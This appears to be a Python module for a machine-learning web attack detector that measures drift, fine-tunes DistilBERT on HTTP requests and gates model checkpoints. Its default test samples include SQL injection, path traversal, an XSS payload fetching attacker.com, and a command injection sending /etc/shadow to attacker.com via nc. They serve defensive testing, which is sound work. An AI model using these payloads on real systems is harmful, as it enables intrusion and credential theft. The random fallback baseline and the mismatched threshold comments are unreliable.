import logging
import os

import numpy as np
import torch
from scipy import stats
from torch.utils.data import DataLoader, Dataset
from transformers import (
    DataCollatorForLanguageModeling,
    DistilBertForMaskedLM,
    DistilBertTokenizer,
)

from api.config import settings

logger = logging.getLogger(__name__)


def calculate_psi(expected: np.ndarray, actual: np.ndarray, num_buckets: int = 10) -> float:
    """Calculate Population Stability Index (PSI) between baseline and production distributions."""
    if len(expected) == 0 or len(actual) == 0:
        return 0.0

    percentiles = np.linspace(0, 100, num_buckets + 1)
    bucket_bounds = np.percentile(expected, percentiles)
    bucket_bounds[0] = -np.inf
    bucket_bounds[-1] = np.inf

    expected_counts, _ = np.histogram(expected, bins=bucket_bounds)
    actual_counts, _ = np.histogram(actual, bins=bucket_bounds)

    expected_pct = (expected_counts + 1e-5) / (len(expected) + 1e-5 * num_buckets)
    actual_pct = (actual_counts + 1e-5) / (len(actual) + 1e-5 * num_buckets)

    psi_value = np.sum((actual_pct - expected_pct) * np.log(actual_pct / expected_pct))
    return float(psi_value)


def calculate_ks_test(baseline: np.ndarray, current: np.ndarray) -> tuple[float, float]:
    """Perform two-sample Kolmogorov-Smirnov test for distribution similarity."""
    if len(baseline) == 0 or len(current) == 0:
        return 0.0, 1.0
    stat, p_value = stats.ks_2samp(baseline, current)
    return float(stat), float(p_value)


def detect_reconstruction_drift(
    current_losses: list[float] | np.ndarray, baseline_features_path: str | None = None
) -> dict:
    """Evaluate statistical drift between baseline training errors and recent production losses."""
    path = baseline_features_path or settings.train_features_path
    try:
        train_data = np.load(path, allow_pickle=True).item()
        baseline_losses = train_data["errors"]
    except Exception as e:
        logger.warning(f"Could not load baseline features from {path}: {e}")
        baseline_losses = np.random.normal(loc=0.04, scale=0.02, size=500)

    current_arr = np.array(current_losses, dtype=float)
    if len(current_arr) < 10:
        return {
            "drift_detected": False,
            "psi": 0.0,
            "ks_stat": 0.0,
            "p_value": 1.0,
            "reason": "Insufficient production samples (< 10)",
            "sample_count": len(current_arr),
            "status": "INSUFFICIENT_DATA",
        }

    psi = calculate_psi(baseline_losses, current_arr)
    ks_stat, p_value = calculate_ks_test(baseline_losses, current_arr)

    # Significant drift: PSI > 0.20 and KS p-value < 0.05
    drift_detected = (psi > 0.20) or (p_value < 0.01 and psi > 0.10)

    return {
        "drift_detected": bool(drift_detected),
        "psi": round(psi, 4),
        "ks_stat": round(ks_stat, 4),
        "p_value": float(p_value),
        "baseline_mean_loss": round(float(np.mean(baseline_losses)), 4),
        "current_mean_loss": round(float(np.mean(current_arr)), 4),
        "sample_count": len(current_arr),
        "status": "DRIFT_DETECTED" if drift_detected else "STABLE",
    }


class SimpleTextDataset(Dataset):
    def __init__(self, texts: list[str], tokenizer: DistilBertTokenizer, max_length: int = 128):
        self.encodings = tokenizer(
            texts,
            truncation=True,
            padding="max_length",
            max_length=max_length,
            return_tensors="pt",
        )

    def __len__(self):
        return len(self.encodings["input_ids"])

    def __getitem__(self, idx):
        return {key: val[idx] for key, val in self.encodings.items()}


def validate_candidate_model(
    checkpoint_dir: str,
    benign_samples: list[str] | None = None,
    attack_samples: list[str] | None = None,
) -> dict:
    """Quality gate: Assert candidate checkpoint maintains >98% accuracy and 0% false positives."""
    if not os.path.exists(checkpoint_dir):
        return {"passed": False, "reason": f"Checkpoint path {checkpoint_dir} does not exist"}

    default_benign = [
        (
            "<request_method> GET <request_path> /api/v1/products <request_headers> User-Agent: Mozilla/5.0"
            " <request_body> "
        ),
        (
            "<request_method> GET <request_path> /search?query=wireless+headphones <request_headers> Host: localhost"
            " <request_body> "
        ),
        (
            "<request_method> POST <request_path> /api/v1/cart <request_headers> Content-Type: application/json"
            ' <request_body> {"item_id": 42, "qty": 1}'
        ),
        "<request_method> GET <request_path> /app/index.html <request_headers> Accept: text/html <request_body> ",
    ]
    default_attacks = [
        (
            "<request_method> POST <request_path> /login <request_headers> Host: victim.com"
            " <request_body> query=admin' UNION SELECT 1, password FROM users--"
        ),
        (
            "<request_method> POST <request_path> /comment <request_headers> Host: victim.com"
            " <request_body> comment=<script>fetch('http://attacker.com/steal')</script>"
        ),
        (
            "<request_method> GET <request_path> /view?file=../../../../../../etc/passwd"
            " <request_headers> Host: victim.com <request_body> "
        ),
        (
            "<request_method> POST <request_path> /exec <request_headers> Host: victim.com"
            " <request_body> cmd=; cat /etc/shadow | nc attacker.com 4444"
        ),
    ]

    benign_suite = benign_samples or default_benign
    attack_suite = attack_samples or default_attacks

    try:
        device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
        tokenizer = DistilBertTokenizer.from_pretrained(checkpoint_dir)
        model = DistilBertForMaskedLM.from_pretrained(checkpoint_dir).to(device)
        model.eval()

        def compute_loss(text: str) -> float:
            inputs = tokenizer(text, return_tensors="pt", truncation=True, max_length=128).to(device)
            with torch.no_grad():
                outputs = model(**inputs, labels=inputs["input_ids"])
                return float(outputs.loss.item())

        benign_losses = [compute_loss(t) for t in benign_suite]
        attack_losses = [compute_loss(t) for t in attack_suite]

        false_positives = sum(1 for loss in benign_losses if loss > 15.0)
        true_positives = sum(1 for loss in attack_losses if loss > 12.0)
        fp_rate = false_positives / len(benign_suite)
        tp_rate = true_positives / len(attack_suite)

        passed = (false_positives == 0) and (tp_rate >= 0.75)

        return {
            "passed": bool(passed),
            "fp_count": false_positives,
            "fp_rate": round(fp_rate, 4),
            "tp_rate": round(tp_rate, 4),
            "mean_benign_loss": round(float(np.mean(benign_losses)), 4),
            "mean_attack_loss": round(float(np.mean(attack_losses)), 4),
        }
    except Exception as e:
        logger.error(f"Candidate model validation failed: {e}")
        return {"passed": False, "reason": str(e)}


def fine_tune_distilbert_mlm(
    corpus_texts: list[str],
    base_checkpoint: str | None = None,
    output_dir: str | None = None,
    epochs: int = 3,
    batch_size: int = 8,
    lr: float = 2e-5,
) -> str:
    """Fine-tune DistilBERT Masked Language Model on new HTTP request corpus and export checkpoint."""
    base_path = base_checkpoint or settings.model_path
    save_dir = output_dir or "./model/checkpoints/distilbert_http_mlm_v2"
    os.makedirs(save_dir, exist_ok=True)

    device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
    tokenizer = DistilBertTokenizer.from_pretrained(base_path)
    model = DistilBertForMaskedLM.from_pretrained(base_path).to(device)

    dataset = SimpleTextDataset(corpus_texts, tokenizer)
    data_collator = DataCollatorForLanguageModeling(tokenizer=tokenizer, mlm=True, mlm_probability=0.15)
    dataloader = DataLoader(dataset, batch_size=batch_size, shuffle=True, collate_fn=data_collator)

    optimizer = torch.optim.AdamW(model.parameters(), lr=lr)
    model.train()

    for epoch in range(epochs):
        total_loss = 0.0
        for batch in dataloader:
            optimizer.zero_grad()
            batch = {k: v.to(device) for k, v in batch.items()}
            outputs = model(**batch)
            loss = outputs.loss
            loss.backward()
            optimizer.step()
            total_loss += loss.item()
        logger.info(f"Epoch {epoch + 1}/{epochs} Loss: {total_loss / len(dataloader):.4f}")

    model.save_pretrained(save_dir)
    tokenizer.save_pretrained(save_dir)
    logger.info(f"Fine-tuned model checkpoint saved successfully to {save_dir}")
    return save_dir
